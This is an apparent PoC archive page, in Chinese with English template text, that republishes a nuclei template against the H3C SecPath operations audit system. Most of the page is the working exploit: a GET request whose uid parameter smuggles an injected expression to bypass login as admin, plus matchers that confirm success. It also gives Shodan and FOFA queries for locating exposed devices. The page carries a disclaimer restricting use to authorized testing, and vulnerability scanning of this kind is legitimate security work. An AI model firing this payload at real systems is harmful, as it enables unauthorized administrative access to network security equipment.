---
title: 'unauthorized-h3csecparh-login: H3C Server - Unauthenticated Access'
cve: ''
severity: 高危
type: ''
vendor: h3c
product: H3C Server
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/unauthorized-h3csecparh-login.yaml
biupoc_url: https://poc.biu.life/ti/2wRLy978K5IZxf-gvNirWqRXZOpe0IB8c3jThIb5mNZa8EVyd7m1VkMLcuHX-lf4rmOXS8nT18vEZALYT3dLvAXMBwerjbmSsWPiLamZlK23Sgvv8uko
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/misconfiguration/unauthorized-h3csecparh-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/commits?after=a3fbef4bfc2fa27f59b23013b8507a1dc531a9ca+34
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/ShadowHackrs/Nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.0.1
---

# unauthorized-h3csecparh-login: H3C Server - Unauthenticated Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2wRLy978K5IZxf-gvNirWqRXZOpe0IB8c3jThIb5mNZa8EVyd7m1VkMLcuHX-lf4rmOXS8nT18vEZALYT3dLvAXMBwerjbmSsWPiLamZlK23Sgvv8uko) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：H3C Server
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

H3C server was able to be accessed with no authentication requirements in place.

## PoC

```yaml
id: unauthorized-h3csecparh-login

info:
  name: H3C Server - Unauthenticated Access
  author: ritikchaddha
  severity: high
  description: H3C server was able to be accessed with no authentication requirements in place.
  classification:
    cpe: cpe:2.3:h:h3c:secpath_f5060:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: h3c
    product: secpath_f5060
    shodan-query: http.html:"H3C-SecPath-运维审计系统"
    fofa-query: app="H3C-SecPath-运维审计系统" && body="2018"
  tags: h3c,default-login,unauth,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/audit/gui_detail_view.php?token=1&id=%5C&uid=%2Cchr(97))%20or%201:%20print%20chr(121)%2bchr(101)%2bchr(115)%0d%0a%23&login=admin"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "admin"
          - "审计管理员"
          - "错误的id"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022043192796653f426968858547f264204ba35e7c76b6fa9eade85d211aca312a63022100fe83e26b40cdd4af9874fb1c0c3de8a0682e34d8cc0806f3e533781b7a727524:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_unauthorized-h3csecparh-login-h3c-server-unauthenticated-access.yaml`](../../pocs/2025/2025_unauthorized-h3csecparh-login-h3c-server-unauthenticated-access.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/unauthorized-h3csecparh-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/misconfiguration/unauthorized-h3csecparh-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/commits?after=a3fbef4bfc2fa27f59b23013b8507a1dc531a9ca+34
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/ShadowHackrs/Nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.0.1
